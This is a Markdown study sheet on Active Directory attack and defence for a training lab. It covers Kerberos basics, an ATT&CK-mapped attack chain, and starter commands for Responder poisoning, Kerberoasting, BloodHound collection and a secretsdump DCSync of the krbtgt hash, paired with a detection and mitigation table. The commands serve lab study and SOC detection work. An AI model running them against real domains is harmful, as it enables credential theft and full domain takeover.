# Active Directory Notes

## Concepts

| Term | Meaning |
| --- | --- |
| Forest, domain, OU | Trust boundary, administrative unit, container for objects and GPOs |
| Domain Controller (DC) | Hosts AD, runs Kerberos KDC, holds `NTDS.dit` |
| SPN | Service Principal Name; ties a service to an account |
| SYSVOL / GPO | Shared policies; old GPP passwords (`cpassword`) were a classic leak |
| ACL / DACL | Permissions on AD objects; abuse paths like `GenericAll`, `WriteDACL`, `ForceChangePassword` |
| ADCS | Certificate services; misconfigured templates allow escalation (ESC1 to ESC8) |
| trusts | Domain and forest relationships that open lateral paths |

## Kerberos flow

1. **AS-REQ / AS-REP:** client proves identity and gets a TGT (encrypted with the `krbtgt` key).
2. **TGS-REQ / TGS-REP:** client presents the TGT and gets a service ticket for an SPN.
3. **AP-REQ:** client presents the service ticket to the service.

## Attack path (lab sequence)

| Stage | Technique | Tool | ATT&CK |
| --- | --- | --- | --- |
| Initial foothold | LLMNR/NBT-NS poisoning, capture NetNTLMv2 | Responder | T1557.001 |
| Crack | Offline cracking of captured hashes | Hashcat (`-m 5600`) | T1110.002 |
| Relay | SMB/LDAP relay where signing is off | `ntlmrelayx` (Impacket) | T1557.001 |
| Enumerate | Users, groups, shares, ACLs, paths to admin | NetExec, BloodHound, ldapsearch | T1087, T1069, T1018 |
| Roast | Kerberoasting (SPN accounts) | `GetUserSPNs.py` | T1558.003 |
| Roast | AS-REP roasting (no pre-auth) | `GetNPUsers.py` | T1558.004 |
| Credential reuse | Spray, pass-the-hash | NetExec | T1110.003, T1550.002 |
| Lateral movement | SMB exec, WinRM, RDP | NetExec, `evil-winrm`, `psexec.py` | T1021 |
| Privilege escalation | ACL abuse, ADCS template abuse, delegation | BloodHound, Certipy | T1098, T1649 |
| Domain dominance | DCSync | `secretsdump.py` | T1003.006 |
| Persistence (lab demo) | Golden ticket concept | Impacket / Mimikatz | T1558.001 |

## Command starters (lab)

```bash
nmap -p 53,88,135,139,389,445,464,636,3268,3389,5985 -sCV 10.10.10.0/24
netexec smb 10.10.10.0/24 --gen-relay-list relay.txt      # hosts with SMB signing not required
netexec smb dc01 -u user -p 'Pass' --users --shares
sudo responder -I eth0 -dwv                               # capture NetNTLM in lab
GetUserSPNs.py lab.local/user:'Pass' -dc-ip 10.10.10.10 -request
GetNPUsers.py lab.local/ -usersfile users.txt -dc-ip 10.10.10.10 -no-pass
bloodhound-python -u user -p 'Pass' -d lab.local -ns 10.10.10.10 -c All
secretsdump.py lab.local/admin:'Pass'@10.10.10.10 -just-dc-user krbtgt
certipy find -u user@lab.local -p 'Pass' -dc-ip 10.10.10.10 -vulnerable -stdout
```

## Defences and detections (write these into the SOC lab)

| Attack | Defence | Detection signal |
| --- | --- | --- |
| LLMNR/NBT-NS poisoning | Disable LLMNR and NBT-NS, SMB signing | Name resolution broadcasts, Responder traffic |
| Kerberoasting | Long random passwords, gMSA, AES only | Event 4769 with RC4 (`0x17`) ticket encryption for many SPNs |
| AS-REP roasting | Require pre-authentication | Event 4768 with pre-auth type 0 |
| Pass-the-hash | Credential Guard, LAPS, tiered admin | Event 4624 logon type 3 with NTLM from unusual source |
| DCSync | Limit replication rights | Event 4662 with replication GUIDs from non-DC |
| NTLM relay | SMB and LDAP signing, channel binding, EPA | Auth from unexpected host to DC |
| ADCS abuse | Fix templates, manager approval | Event 4886 / 4887 anomalies |

## Lab evidence

- [ ] Domain: ______ | Chain documented: ______ | Detection rules: ______ | Evidence: `evidence/network/`
